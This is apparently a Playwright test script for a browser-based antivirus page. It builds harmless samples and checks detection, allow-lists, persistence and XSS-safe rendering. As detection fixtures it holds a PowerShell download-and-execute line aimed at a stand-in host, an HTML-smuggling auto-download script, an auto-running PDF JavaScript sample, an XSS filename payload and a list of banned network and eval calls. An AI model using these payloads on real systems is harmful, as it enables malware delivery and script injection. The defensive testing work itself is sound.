#!/usr/bin/env node
/*
 * verify-aegis-av.mjs — AEGIS AntiVirus（security-toolkit.html）の必須チェック
 *
 * 「例外0件＝動いている」ではない。このページの無言の壊れ方（2026-12 改修で判明）:
 *   - UTF-16 で保存されたスクリプト（Windows の .ps1 に多い）は1バイトおきに 00 が挟まり、
 *     規則が1つも当たらず「脅威なし」になる（例外は出ない）
 *   - PDF の圧縮ストリームは乱数に近く、/JS や /AA が偶然現れて誤検出する。逆に辞書を
 *     /ObjStm に入れた PDF や /J#53 の16進エスケープは、開かない・戻さないと見逃す
 *   - ZIP の中身を開かないと EICAR すら素通りする。開くなら上限が要る（無いと数KBのZIP爆弾でタブが落ちる）
 *   - 再読み込みで state.threats は空になる。未処理件数を持ち越さないと「問題なし」に見える
 *   - 許可リストに入れたものを再スキャンのたびに報告する／壊れた保存データでスキャンごと落ちる
 *   - 0件のスキャンを「脅威は見つかっていません」と表示する
 *   - 外部由来のファイル名を innerHTML で描くとそのまま実行される（全ページ同一オリジン）
 *
 * 検査用の窓口は window.AEGIS_AV（ページ末尾）。関数を足したらここにも足すこと。
 *
 * 使い方:
 *   node scripts/verify-aegis-av.mjs            # 通常検査
 *   node scripts/verify-aegis-av.mjs --inject   # 故障注入: ソースを壊して ❌ が出ることを確かめる
 *   CHROMIUM_PATH=<chrome.exe> で使うブラウザを指定できる（Playwright 同梱ブラウザが無い環境用）
 */
import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import zlib from 'node:zlib';
import { fileURLToPath } from 'node:url';
import { chromium } from 'playwright';

const PAGE = 'security-toolkit.html';
const INJECT = process.argv.includes('--inject');
const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const MIME = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript; charset=utf-8', '.css': 'text/css; charset=utf-8',
  '.json': 'application/json; charset=utf-8', '.webp': 'image/webp', '.png': 'image/png', '.svg': 'image/svg+xml', '.jpg': 'image/jpeg' };

// 故障注入: [名前, 置換前, 置換後]。置換前が見つからなければ「注入が空振り」として即エラーにする
const INJECTIONS = [
  ['UTF-16 の復号を外す', 'function decodeText(bytes, text) {', "function decodeText(bytes, text) { return /\\x00/.test(text.slice(0, 1024)) ? '' : text;"],
  ['BOM無し UTF-16LE の判定を外す', "if (z >= n / 2 * 0.9 && p >= n / 2 * 0.9) return dec('utf-16le', 0);", ''],
  ['ZIP の中身を開かない', 'for (const e of (HAS_INFLATE ? list : []))', 'for (const e of [])'],
  ['ZIP 展開の上限を外す', 'readZipEntry(zblob, e, Math.min(LIMITS.zipEntryBytes, ctx.budget))', 'readZipEntry(zblob, e, Infinity)'],
  ['PDF のストリーム除去をやめる', 'const raw = await pdfStructure(bytes, text);', 'const raw = text + await pdfStructure(bytes, text);'],
  ['PDF の ObjStm を開かない', "/\\/ObjStm\\b/.test(dict) && /\\/FlateDecode\\b/.test(dict)", 'false'],
  ['PDF の16進エスケープを戻さない', 'const st = raw.replace(/#([0-9a-f]{2})/gi, (_, h) => String.fromCharCode(parseInt(h, 16)));', 'const st = raw;'],
  ['HTMLスマグリングの規則を外す', "add(5, '埋め込んだデータを復元して自動で保存させる（HTMLスマグリング）')", '0'],
  ['許可リスト照合を外す', 'if (isAllowed(allowed, hit.hash, item.path, f)) allowedHits++;', 'if (false) allowedHits++;'],
  ['許可リストをハッシュだけで照合する', "function isAllowed(set, hash, path, file) { return (!!hash && set.has(hash)) || set.has(metaKey(path, file)); }", 'function isAllowed(set, hash, path, file) { return set.has(threatKey(hash, path, file)); }'],
  ['1件の打ち切りを「一部だけ検査」に数えない', 'if (got.truncated) partial = true;', ''],
  ['未処理の持ち越しを外す', "carry: Math.max(0, Math.floor(store.num('av.open', 0))),", 'carry: 0,'],
  ['起動時に av.open を 0 で書き戻す', 'renderThreats(); renderHistory(); renderAllow(); refreshStatus(); renderFolders();', 'saveOpen(); renderThreats(); renderHistory(); renderAllow(); refreshStatus(); renderFolders();'],
  ['壊れた保存データを配列として信用する', 'arr(k) { const v = this.get(k, []); return Array.isArray(v) ? v : []; },', 'arr(k) { return this.get(k, []); },'],
  ['0件スキャンを ok にする', "state.lastScan.files === 0 ? 'empty' : ", ''],
  ['ファイル名を innerHTML で描く', "d.appendChild(el('div', 't-path', t.path + ' (' + fmtBytes(t.file.size) + ')'));", "{ const pe = el('div', 't-path'); pe.innerHTML = t.path + ' (' + fmtBytes(t.file.size) + ')'; d.appendChild(pe); }"],
];

/* ---------- 検体（すべて無害。EICAR は業界標準のテスト文字列で、ここでも分割して組み立てる） ---------- */
function crc32(buf) { let c, crc = 0xFFFFFFFF; for (const b of buf) { c = (crc ^ b) & 0xFF; for (let k = 0; k < 8; k++) c = c & 1 ? (c >>> 1) ^ 0xEDB88320 : c >>> 1; crc = (crc >>> 8) ^ c; } return (crc ^ 0xFFFFFFFF) >>> 0; }
function zip(entries, { corrupt = false } = {}) {
  const locals = [], cds = []; let off = 0;
  for (const e of entries) {
    const name = Buffer.from(e.name), data = Buffer.from(e.data), method = e.store ? 0 : 8;
    let comp = method ? zlib.deflateRawSync(data) : data;
    if (corrupt) { comp = Buffer.from(comp); comp.fill(0xFF, 2, Math.min(comp.length, 40)); }
    const crc = crc32(data);
    const lh = Buffer.alloc(30); lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt16LE(method, 8);
    lh.writeUInt32LE(crc, 14); lh.writeUInt32LE(comp.length, 18); lh.writeUInt32LE(data.length, 22); lh.writeUInt16LE(name.length, 26);
    const cd = Buffer.alloc(46); cd.writeUInt32LE(0x02014b50, 0); cd.writeUInt16LE(20, 4); cd.writeUInt16LE(20, 6); cd.writeUInt16LE(method, 10);
    cd.writeUInt32LE(crc, 16); cd.writeUInt32LE(comp.length, 20); cd.writeUInt32LE(data.length, 24); cd.writeUInt16LE(name.length, 28); cd.writeUInt32LE(off, 42);
    locals.push(lh, name, comp); cds.push(cd, name); off += 30 + name.length + comp.length;
  }
  const cdBuf = Buffer.concat(cds);
  const eocd = Buffer.alloc(22); eocd.writeUInt32LE(0x06054b50, 0); eocd.writeUInt16LE(entries.length, 8); eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cdBuf.length, 12); eocd.writeUInt32LE(off, 16);
  return Buffer.concat([...locals, cdBuf, eocd]);
}
const EICAR = ['X5O!P%@AP[4\\PZX54(P^)7CC)7}$', 'EICAR-STANDARD-', 'ANTIVIRUS-TEST-FILE!$H+H*'].join('');
const evilPs = '$c = New-Object Net.WebClient\r\nIEX (New-Object Net.WebClient).DownloadString("http://example.invalid/a")\r\n';
const zEicar = zip([{ name: 'docs/readme.txt', data: 'hello' }, { name: 'tools/test.com', data: EICAR }]);
const rnd = Buffer.concat([Buffer.from('xx/JS yy/AA zz/OpenAction '), Buffer.alloc(2000, 0x41)]);
const objstm = zlib.deflateSync(Buffer.from('3 0 << /S /JavaScript /JS (app.alert(1)) >> 4 0 << /OpenAction 3 0 R >>'));
const B = (b) => Buffer.from(b).toString('base64');
const SAMPLES = {
  utf16: B(Buffer.concat([Buffer.from([0xFF, 0xFE]), Buffer.from(evilPs, 'utf16le')])),
  utf16nobom: B(Buffer.from(evilPs, 'utf16le')),
  ascii: B(evilPs),
  zEicar: B(zEicar),
  zStored: B(zip([{ name: 'a.txt', data: EICAR, store: true }])),
  zNested: B(zip([{ name: 'inner.zip', data: zEicar }])),
  zCorrupt: B(zip([{ name: 'x.txt', data: 'A'.repeat(5000) + evilPs }], { corrupt: true })),
  zBig: B(zip([{ name: 'big.bin', data: Buffer.alloc(20 * 1024 * 1024) }])),
  zScript: B(zip([{ name: 'run.ps1', data: evilPs }])),
  zClean: B(zip([{ name: 'a.txt', data: 'hello world' }])),
  pdfFalse: B(Buffer.concat([Buffer.from('%PDF-1.7\n1 0 obj << /Length 2026 /Filter /FlateDecode >>\nstream\n'), rnd, Buffer.from('\nendstream\nendobj\ntrailer << /Root 1 0 R >>\n%%EOF\n')])),
  // /S /JavaScript を併記すると /J#53 を戻さなくても JS 判定が当たり、検査にならない（故障注入ですり抜けた）。/J#53 だけにする
  pdfHex: B('%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction 2 0 R >>\nendobj\n2 0 obj << /J#53 (app.alert(1)) >>\nendobj\n%%EOF\n'),
  pdfHexOnly: B('%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction 2 0 R >>\nendobj\n2 0 obj << /S /J#61vaScript >>\nendobj\n%%EOF\n'),
  pdfObjStm: B(Buffer.concat([Buffer.from('%PDF-1.7\n5 0 obj << /Type /ObjStm /N 2 /First 8 /Filter /FlateDecode /Length ' + objstm.length + ' >>\nstream\r\n'), objstm, Buffer.from('\r\nendstream\nendobj\n%%EOF\n')])),
  smuggle: B('<script>var d=atob("' + 'QUFB'.repeat(1000) + '");var u=URL.createObjectURL(new Blob([d]));var a=document.createElement("a");a.href=u;a.download="x.exe";a.click();</script>'),
  plainHtml: B('<!doctype html><title>x</title><p>hello</p><script>console.log(1)</script>'),
};

function startServer(overrideHtml) {
  const server = http.createServer((req, res) => {
    const url = decodeURIComponent(req.url.split('?')[0]);
    if (url === '/favicon.ico') { res.writeHead(204); res.end(); return; }
    if (overrideHtml && url === '/' + PAGE) { res.writeHead(200, { 'Content-Type': MIME['.html'] }); res.end(overrideHtml); return; }
    const file = path.join(ROOT, url === '/' ? PAGE : url.replace(/^\//, ''));
    if (!file.startsWith(ROOT) || !fs.existsSync(file) || fs.statSync(file).isDirectory()) { res.writeHead(404); res.end('not found'); return; }
    res.writeHead(200, { 'Content-Type': MIME[path.extname(file)] || 'application/octet-stream' });
    fs.createReadStream(file).pipe(res);
  });
  return new Promise((r) => server.listen(0, '127.0.0.1', () => r({ server, base: `http://127.0.0.1:${server.address().port}` })));
}

async function run(overrideHtml, quiet) {
  const { server, base } = await startServer(overrideHtml);
  let pass = 0, fail = 0;
  const check = (name, cond, extra = '') => {
    cond = !!cond; cond ? pass++ : fail++;
    if (!quiet || !cond) console.log(`  ${cond ? '✅' : '❌'} ${name}${extra ? '  ' + String(extra).slice(0, 240) : ''}`);
  };
  const browser = await chromium.launch({
    executablePath: process.env.CHROMIUM_PATH || (fs.existsSync('/opt/pw-browsers/chromium') ? '/opt/pw-browsers/chromium' : undefined),
    args: ['--no-sandbox'],
  });
  const ctx = await browser.newContext({ viewport: { width: 1280, height: 900 }, acceptDownloads: true });
  const page = await ctx.newPage();
  const errors = [], missing = [], external = [];
  page.on('pageerror', (e) => errors.push('pageerror: ' + e.message));
  page.on('console', (m) => { if (m.type() === 'error' && !/Failed to load resource/.test(m.text())) errors.push('console: ' + m.text()); });
  page.on('request', (r) => { if (!r.url().startsWith(base) && !/^(data|blob):/.test(r.url())) external.push(r.url()); });
  page.on('response', (r) => { if (r.status() >= 400 && r.url().startsWith(base)) missing.push(`${r.status()} ${r.url()}`); });
  // GameKit と同じく、非同期の失敗は pageerror に出ないことがある。unhandledrejection も合算する
  await page.addInitScript(() => { window.__rej = []; addEventListener('unhandledrejection', (e) => window.__rej.push(String(e.reason && e.reason.stack || e.reason))); });
  const rejections = () => page.evaluate(() => window.__rej.slice()).catch(() => ['(評価できない)']);
  const allErrors = async () => [...errors, ...(await rejections()).map((x) => 'unhandledrejection: ' + x)];

  // スキャンの完了を待つ。故障版で終わらなくても検査を止めない（時間で見切って false）
  const waitScan = async (fn) => {
    const prev = await page.evaluate(() => (AEGIS_AV.state.summary && AEGIS_AV.state.summary.at) || 0);
    await fn();
    return page.waitForFunction((p) => !AEGIS_AV.state.scanning && AEGIS_AV.state.summary && AEGIS_AV.state.summary.at > p, prev, { timeout: 15000 })
      .then(() => true, () => false);
  };
  const eicarButton = () => waitScan(async () => { await page.click('#tab-home'); await page.click('#btn-eicar'); });
  const fresh = async () => {
    await page.goto(`${base}/${PAGE}`, { waitUntil: 'load' });
    await page.evaluate(async () => { localStorage.clear(); try { for (const x of await AEGIS_AV.qdb.all()) await AEGIS_AV.qdb.del?.(x.id); } catch (e) {} });
    await page.reload({ waitUntil: 'load' });
  };

  console.log(`\n▶ ${PAGE}${overrideHtml ? '（故障注入版）' : ''}`);
  // 故障版ではページのスクリプトが丸ごと落ちて窓口が無くなることがある。検査を止めず「不合格」として数える
  try {

  // 1. 起動
  await fresh();
  check('例外0件で起動', (await allErrors()).length === 0, (await allErrors()).slice(0, 2).join(' | '));
  check('404アセット0件', missing.length === 0, missing.slice(0, 3).join(' | '));
  check('検査用の窓口 window.AEGIS_AV がある', await page.evaluate(() => !!(window.AEGIS_AV && AEGIS_AV.scanFile && AEGIS_AV.runScan)));
  check('起動時は「まだスキャンしていません」', (await page.textContent('#st-title')).includes('まだスキャン'));

  // 2. 動作テストボタン（EICAR＋二重拡張子の見本＋無害な1件）
  check('（準備）動作テストのスキャンが終わる', await eicarButton());
  const names = await page.evaluate(() => AEGIS_AV.state.threats.map((t) => t.name + ':' + t.severity + ':' + t.path));
  check('動作テストで EICAR と二重拡張子の2件だけを検出', names.length === 2 && names.some((n) => /^EICAR/.test(n)) && names.some((n) => /invoice\.pdf\.vbs/.test(n)), names.join(', '));
  check('検出があれば検出タブへ切り替わる', await page.isVisible('#panel-threats'));
  check('状態表示が「危険」になる', (await page.getAttribute('#st-title', 'class')).includes('bad'));
  check('カードごとに 隔離/削除/無視/許可 の4操作', (await page.$$eval('#threat-list [data-act]', (b) => b.map((x) => x.dataset.act).join(','))) === 'quarantine,delete,ignore,allow,quarantine,delete,ignore,allow');
  const [dl] = await Promise.all([page.waitForEvent('download', { timeout: 5000 }).catch(() => null), page.click('#btn-report')]);
  let rep = null; try { rep = JSON.parse(fs.readFileSync(await dl.path(), 'utf8')); } catch (e) {}
  check('レポートJSONに件数・脅威・ハッシュが入る', rep && rep.scan && rep.scan.files === 3 && rep.threats.length === 2 && rep.threats.every((t) => t.hash), rep && JSON.stringify(rep.scan));

  // 3. 検出エンジン（中身を見る）
  const eng = await page.evaluate(async (S) => {
    const A = window.AEGIS_AV, dec = (b) => Uint8Array.from(atob(b), (c) => c.charCodeAt(0));
    const run = async (k, n, o) => {
      const st = {};
      try {
        const r = await A.scanFile(new File([dec(S[k])], n), n, Object.assign({ stats: st }, o || {}));
        return { r: r && { name: r.name, sev: r.severity, reasons: r.reasons }, st };
      } catch (e) { return { r: null, st, err: String(e) }; }
    };
    const out = {};
    // [結果の名前, 検体, ファイル名, scanFile の opts]
    for (const [key, k, n, o] of [['utf16', 'utf16', 'a.ps1'], ['utf16nobom', 'utf16nobom', 'b.ps1'], ['ascii', 'ascii', 'c.ps1'],
      ['zEicar', 'zEicar', 'x.zip'], ['zEicarNoHeur', 'zEicar', 'x.zip', { heur: false }], ['zStored', 'zStored', 'y.zip', { heur: false }],
      ['zNested', 'zNested', 'n.zip'], ['zCorrupt', 'zCorrupt', 'c.zip'], ['zBig', 'zBig', 'big.zip'], ['zScript', 'zScript', 's.zip'], ['zClean', 'zClean', 'clean.zip'],
      ['pdfFalse', 'pdfFalse', 'f.pdf'], ['pdfHex', 'pdfHex', 'h.pdf'], ['pdfHexOnly', 'pdfHexOnly', 'h2.pdf'], ['pdfObjStm', 'pdfObjStm', 'o.pdf'],
      ['smuggle', 'smuggle', 'invoice.html'], ['plainHtml', 'plainHtml', 'page.html']]) {
      out[key] = await run(k, n, o);
    }
    out.list = await A.listZip(new File([dec(S.zEicar)], 'x.zip')).then((l) => l && l.map((e) => e.name), () => null);
    out.limit = A.LIMITS.zipEntryBytes;
    await new Promise((r) => setTimeout(r, 300));
    return out;
  }, SAMPLES);
  const R = (k) => eng[k] && eng[k].r;
  const J = (k) => JSON.stringify(eng[k]);
  check('（対照）ASCII の PowerShell ダウンローダを検出', R('ascii'), J('ascii'));
  check('UTF-16LE(BOMあり) の PowerShell を同じ強さで検出', R('utf16') && R('ascii') && R('utf16').sev === R('ascii').sev, J('utf16'));
  check('UTF-16LE(BOM無し) の PowerShell を同じ強さで検出', R('utf16nobom') && R('ascii') && R('utf16nobom').sev === R('ascii').sev, J('utf16nobom'));
  check('ZIP(deflate) 内の EICAR を検出', R('zEicar') && /EICAR/.test(R('zEicar').name), J('zEicar'));
  check('ヒューリスティックOFFでも ZIP 内の EICAR を検出', R('zEicarNoHeur') && /EICAR/.test(R('zEicarNoHeur').name), J('zEicarNoHeur'));
  check('無圧縮ZIP 内の EICAR を検出（ヒューリOFF）', R('zStored') && /EICAR/.test(R('zStored').name), J('zStored'));
  check('入れ子ZIP 内の EICAR を検出', R('zNested') && /EICAR/.test(R('zNested').name), J('zNested'));
  check('ZIP 内のスクリプトを展開して検査（📦 付きの理由）', R('zScript') && R('zScript').reasons.some((x) => x.includes('📦')), J('zScript'));
  check('（対照）無害なZIPは報告しない', R('zClean') === null, J('zClean'));
  check('壊れたZIPでも例外にならない', !eng.zCorrupt.err, J('zCorrupt'));
  check('20MB の展開は1件 8MB の上限で打ち切る', eng.limit === 8 * 1024 * 1024 && eng.zBig.st.inflated === eng.limit && !eng.zBig.err, 'inflated=' + eng.zBig.st.inflated);
  check('1件だけ上限で打ち切ったZIPも「一部だけ検査」に数える', (eng.zBig.st.partial || 0) >= 1, 'partial=' + eng.zBig.st.partial);
  check('listZip が中央ディレクトリから一覧を返す', (eng.list || []).join() === 'docs/readme.txt,tools/test.com', String(eng.list));
  check('PDF: 圧縮ストリーム内の偶然の /JS /AA で誤検出しない', R('pdfFalse') === null, J('pdfFalse'));
  check('PDF: /J#53 を /JS に戻して「自動実行」まで検出（high）', R('pdfHex') && R('pdfHex').sev === 'high' && R('pdfHex').reasons.some((x) => x.includes('自動実行')), J('pdfHex'));
  check('PDF: /J#61vaScript ＋ OpenAction も自動実行として検出', R('pdfHexOnly') && R('pdfHexOnly').reasons.some((x) => x.includes('自動実行')), J('pdfHexOnly'));
  check('PDF: ObjStm を展開して /JS + /OpenAction を検出', R('pdfObjStm') && R('pdfObjStm').reasons.some((x) => x.includes('自動実行')), J('pdfObjStm'));
  check('HTMLスマグリングを検出', R('smuggle') && /Smuggling/.test(R('smuggle').name), J('smuggle'));
  check('（対照）普通のHTMLは報告しない', R('plainHtml') === null, J('plainHtml'));
  check('エンジン検査で未処理の Promise 拒否なし', (await rejections()).length === 0, (await rejections()).join(' | '));

  // 4. 許可リスト
  await page.evaluate(() => { const t = AEGIS_AV.state.threats.find((x) => /EICAR/.test(x.name)); return t && AEGIS_AV.act(t, 'allow'); });
  check('許可リストに1件入る', (await page.evaluate(() => AEGIS_AV.allowList().length)) === 1);
  check('設定タブに許可リストが出る', (await page.$$('#allow-list .allow-row')).length === 1);
  check('（準備）再スキャンが終わる', await eicarButton());
  const after = await page.evaluate(() => ({ n: AEGIS_AV.state.threats.length, names: AEGIS_AV.state.threats.map((t) => t.name), allowed: AEGIS_AV.state.summary.allowed }));
  check('再スキャンで許可済みの EICAR は報告しない（残り1件）', after.n === 1 && !after.names.some((x) => /EICAR/.test(x)) && after.allowed === 1, JSON.stringify(after));
  check('完了行に「許可済み 1」', (await page.textContent('#now')).includes('許可済み 1'));
  // スキャンの種類でハッシュを取ったり取らなかったりしても、許可が外れない（クイックは16MB超のハッシュを省く）
  const cross = await page.evaluate(async () => {
    const A = AEGIS_AV;
    // 中身はファイルごとに変える（同じ中身だと、先に許可した方のハッシュで一致してしまい検査にならない）
    const mk = (n) => new File(['Set sh = CreateObject("WScript.' + 'Shell")\r\n\' ' + n + '\r\n'], n, { lastModified: 1700000000000 });
    const hashed = A.PROFILES.files, nohash = Object.assign({}, A.PROFILES.files, { maxHash: 1 });
    const scan = async (n, prof) => { await A.runScan(A.fromFileList([mk(n)], prof), 'X', 1, prof); return A.state.threats.filter((t) => t.status === 'open').length; };
    const out = {};
    out.a1 = await scan('a.pdf.vbs', hashed);                 // ハッシュありで検出 → 許可
    await A.act(A.state.threats[0], 'allow');
    out.a2 = await scan('a.pdf.vbs', nohash);                 // ハッシュなしで再スキャン → 報告しない
    out.b1 = await scan('b.pdf.vbs', nohash);                 // ハッシュなしで検出 → 許可
    await A.act(A.state.threats[0], 'allow');
    out.b2 = await scan('b.pdf.vbs', hashed);                 // ハッシュありで再スキャン → 報告しない
    return out;
  });
  check('ハッシュありで許可したものを、ハッシュなしのスキャンでも報告しない', cross.a1 === 1 && cross.a2 === 0, JSON.stringify(cross));
  check('ハッシュなしで許可したものを、ハッシュありのスキャンでも報告しない', cross.b1 === 1 && cross.b2 === 0, JSON.stringify(cross));
  // 後続（再読み込みでの持ち越し）の前提「未処理1件」に戻す
  check('（準備）動作テストを再スキャンして未処理1件に戻す', await eicarButton() && (await page.evaluate(() => AEGIS_AV.state.threats.filter((t) => t.status === 'open').length)) === 1);

  // 5. 再読み込みで未処理を持ち越す（「問題なし」に見せない）
  await page.reload({ waitUntil: 'load' });
  const carry1 = { cls: await page.getAttribute('#st-title', 'class'), sub: await page.textContent('#st-sub'), open: await page.textContent('#s-open') };
  check('再読み込み後も未処理1件を持ち越して「危険」表示', carry1.cls.includes('bad') && carry1.sub.includes('未処理の脅威が 1 件') && carry1.open === '1', JSON.stringify(carry1));
  await page.reload({ waitUntil: 'load' });
  check('2回目の再読み込みでも持ち越しが消えない（起動時の描画で av.open を潰さない）', (await page.textContent('#s-open')) === '1' && (await page.getAttribute('#st-title', 'class')).includes('bad'));

  // 6. 壊れた保存データ
  errors.length = 0;
  await page.evaluate(() => { localStorage.setItem('av.hist', '{"a":1}'); localStorage.setItem('av.allow', '"x"'); localStorage.setItem('av.open', '"zz"'); localStorage.setItem('av.last', '5'); });
  await page.reload({ waitUntil: 'load' });
  check('壊れた保存データでも例外なく起動', (await allErrors()).length === 0, (await allErrors()).slice(0, 2).join(' | '));
  check('壊れた保存データでも起動時は「まだスキャンしていません」', (await page.textContent('#st-title')).includes('まだスキャン'), await page.textContent('#st-title'));
  const scanned = await eicarButton();
  check('壊れた保存データでもスキャンが終わり履歴が1件になる', scanned && (await page.evaluate(() => AEGIS_AV.store.arr('av.hist').length)) === 1);
  check('壊れた保存データでも例外・未処理の拒否なし', (await allErrors()).length === 0, (await allErrors()).slice(0, 2).join(' | '));

  // 7. 0件スキャンと、その対照（無害な1件なら「問題なし」）
  await page.evaluate(() => { for (const t of AEGIS_AV.state.threats) t.status = 'ignored'; });
  await waitScan(() => page.evaluate(() => { AEGIS_AV.runScan(AEGIS_AV.fromFileList([new File(['hello'], 'readme.txt')]), 'clean', 0); }));
  check('（対照）無害な1件のスキャンは「脅威は見つかっていません」', (await page.textContent('#st-title')).includes('脅威は見つかっていません'), await page.textContent('#st-title'));
  await waitScan(() => page.evaluate(() => { AEGIS_AV.runScan(AEGIS_AV.fromFileList([]), 'empty', 0); }));
  const emptyT = await page.textContent('#st-title');
  check('0件スキャンは「問題なし」にしない', emptyT.includes('検査できるファイルがありません') && !emptyT.includes('脅威は見つかっていません'), emptyT);

  // 8. 外部由来のファイル名を HTML として実行しない
  const evilName = '<img src=x onerror="window.__xss=1">.com';
  await waitScan(() => page.evaluate((n) => {
    const E = ['X5O!P%@AP[4\\PZX54(P^)7CC)7}$', 'EICAR-STANDARD-', 'ANTIVIRUS-TEST-FILE!$H+H*'].join('');
    AEGIS_AV.runScan(AEGIS_AV.fromFileList([new File([E], n)]), 'xss', 1);
  }, evilName));
  await page.click('#tab-threats');
  await page.waitForTimeout(300);
  const xss = await page.evaluate(() => ({ fired: window.__xss, imgs: document.querySelectorAll('#threat-list img').length, text: document.getElementById('threat-list').textContent }));
  check('ファイル名のタグは実行されない（img 要素が作られない）', xss.fired === undefined && xss.imgs === 0, JSON.stringify({ fired: xss.fired, imgs: xss.imgs }));
  check('ファイル名はそのまま文字として見える', xss.text.includes('<img src=x'));
  await page.evaluate(() => AEGIS_AV.act(AEGIS_AV.state.threats[0], 'allow'));
  await page.click('#tab-settings').catch(() => {});
  await page.waitForTimeout(200);
  check('許可リストの表示でもファイル名を実行しない', (await page.evaluate(() => window.__xss)) === undefined && (await page.$$('#allow-list img')).length === 0);

  // 9. 390px で横はみ出しなし（全タブ）
  await page.setViewportSize({ width: 390, height: 800 });
  const over = [];
  for (const id of await page.$$eval('.tab-btn', (b) => b.map((x) => x.id))) {
    await page.click('#' + id); await page.waitForTimeout(50);
    const ov = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
    if (ov > 0) over.push(`${id}:${ov}px`);
  }
  check('390px 幅で全タブ横はみ出しなし', over.length === 0, over.join(', '));

  // 10. 通信しない（ファイルの中身を外へ出さない）
  const html = overrideHtml || fs.readFileSync(path.join(ROOT, PAGE), 'utf8');
  // 検出規則の行（{ re: /…/, s:, why: '…' }）は「危険な書き方」を探す側なので、その語を含んでいて当然。除いてから見る
  const scripts = [...html.matchAll(/<script\b[^>]*>([\s\S]*?)<\/script>/gi)].map((m) => m[1]).join('\n')
    .split('\n').filter((l) => !/^\s*\{\s*re:\s*\//.test(l)).join('\n');
  const banned = (scripts.match(/\bfetch\s*\(|XMLHttpRequest|sendBeacon|new\s+WebSocket|new\s+EventSource|\beval\s*\(|new\s+Function\s*\(|importScripts|\.innerHTML\s*=|outerHTML\s*=|insertAdjacentHTML|document\.write\s*\(/g) || []);
  check('スクリプトに fetch / XHR / sendBeacon / eval / new Function / innerHTML代入 が無い', banned.length === 0, banned.join(', '));
  check('検査中に外部への通信 0件', external.length === 0, external.slice(0, 3).join(' | '));

  check('全体を通して例外・console.error・未処理の拒否 0件', (await allErrors()).length === 0, (await allErrors()).slice(0, 3).join(' | '));

  } catch (e) { check('検査が最後まで走る（途中で例外）', false, String(e.message || e).split('\n')[0]); }

  await browser.close(); server.close();
  return { pass, fail };
}

if (!INJECT) {
  const { pass, fail } = await run(null, false);
  console.log(`\n合計: ${pass} 件合格 / ${fail} 件不合格`);
  process.exit(fail ? 1 : 0);
} else {
  const src = fs.readFileSync(path.join(ROOT, PAGE), 'utf8');
  let escaped = 0;
  for (const [name, from, to] of INJECTIONS) {
    if (!src.includes(from)) { console.log(`❌ 注入が空振り（置換前の文字列が見つからない）: ${name}`); process.exit(2); }
    const { fail } = await run(src.replace(from, to), true);
    console.log(`  ${fail > 0 ? '✅ 検出' : '❌ すり抜け'}: ${name}（不合格 ${fail} 件）`);
    if (fail === 0) escaped++;
  }
  console.log(escaped ? `\n❌ ${escaped} 件の故障が検出されませんでした` : '\n✅ 全ての故障を検出しました');
  process.exit(escaped ? 1 : 0);
}
